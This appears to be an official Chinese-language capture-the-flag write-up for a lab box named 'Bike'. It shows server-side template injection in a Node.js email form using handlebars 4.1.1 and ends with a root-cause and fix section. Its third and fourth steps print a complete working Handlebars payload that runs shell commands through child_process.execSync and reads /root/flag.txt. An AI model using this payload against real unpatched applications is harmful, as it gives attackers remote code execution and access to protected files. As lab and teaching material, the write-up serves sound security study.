# Bike — 官方题解

> 本题只要求通过公开 Web 服务取得一个 Flag。虽然 Flag 位于 `/root/flag.txt`，并不要求使用 SSH 或完成本地 Linux 提权。

## 1. 浏览目标

启动 Bike 靶机并访问 `http://<TARGET>/`（HTTP 80）。站点是一个尚未上线的自行车租赁订阅页，提供邮箱表单；另一端口 TCP 22 有 SSH 服务，但本题不需要登录 SSH。

在浏览器正常提交邮箱，可以观察到网站直接显示用户提交的内容。对应的请求是：

```http
POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded

email=student%40example.com
```

## 2. 检查模板处理

对同一邮箱参数尝试 Handlebars 风格的表达式：

```text
{{7*7}}
```

观察服务返回的模板解析异常。对照 `labs/bike/server.js` 可知，应用并非把邮箱作为普通数据传入模板，而是将其拼接到 HTML 模板源代码后再调用 `handlebars.compile()`。在这一设计下，访客可以影响服务端模板的内容。

`labs/bike/package.json` 固定使用 `handlebars@4.1.1`，保留了题目所依据的已知模板注入利用方式。

## 3. 利用受影响的模板运行时

使用以下内容作为 `email` 参数，并通过表单或 Burp Repeater 发送到 `POST /`。发送时应按 `application/x-www-form-urlencoded` 正确编码整个参数：

```handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return process.mainModule.require('child_process').execSync('id -un');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

在此隔离版本中，上述测试应使响应出现 `root`，说明执行位置是后端 Node.js 进程，而非访客浏览器。也可使用 `labs/bike/verify_ssti.py` 了解项目现有的独立网络验证方式。

## 4. 取得 Flag

沿用相同模板结构，将执行内容替换为：

```javascript
return process.mainModule.require('child_process').execSync('cat /root/flag.txt');
```

从 HTTP 响应中取得 `/root/flag.txt` 的完整 Flag，提交到 Challenge。

## 根因与修复

问题不是邮箱字段允许特殊字符本身，而是应用把不可信输入直接并入 Handlebars 模板**源码**并编译。应将固定模板与用户数据分离，通过普通模板变量插值渲染，并升级包含安全修复的 Handlebars 版本。

## 实现依据

本题描述与步骤依据 `labs/bike/server.js`、`labs/bike/package.json`、`labs/bike/Dockerfile`、`labs/bike/README.md` 和 `labs/bike/verify_ssti.py`。已有验证脚本覆盖从 HTTP 请求到读取 Flag 的路径；本次整理未重新运行容器或攻击链。
